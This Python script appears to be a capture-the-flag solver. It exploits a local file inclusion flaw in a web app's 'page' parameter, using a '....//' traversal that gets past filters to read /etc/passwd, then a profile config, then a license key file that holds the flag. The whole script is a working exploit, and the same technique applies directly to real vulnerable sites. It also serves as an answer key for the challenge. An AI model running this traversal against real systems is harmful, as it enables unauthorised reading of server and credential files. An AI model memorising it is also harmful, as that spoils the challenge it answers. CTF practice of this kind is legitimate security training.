#!/usr/bin/env python3
"""Read the active profile through LFI, then include its instance-specific license file."""
import argparse
import re
import urllib.parse
import urllib.request

FLAG_RE = re.compile(r'DataCity\{[0-9A-Za-z_]+\}')
UP = '....//....//'


def include(base, absolute_path):
    url = base + '/?page=' + urllib.parse.quote(UP + absolute_path.lstrip('/'), safe='/')
    with urllib.request.urlopen(url, timeout=15) as response:
        return response.read().decode('utf-8', 'replace')


def solve(base):
    passwd = include(base, '/etc/passwd')
    if 'root:x:0:0' not in passwd:
        raise RuntimeError('LFI traversal did not read the control file')
    profile = include(base, '/etc/chitalnya/profiles/active.conf')
    match = re.search(r'license_file\s*=\s*(\S+\.key)', profile)
    if not match:
        raise RuntimeError('The active profile does not identify a license file')
    body = include(base, match.group(1))
    flag = FLAG_RE.search(body)
    if not flag:
        raise RuntimeError('The selected local resource did not contain the activation key')
    return flag.group(0)


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument('base_url')
    print(solve(parser.parse_args().base_url.rstrip('/')))
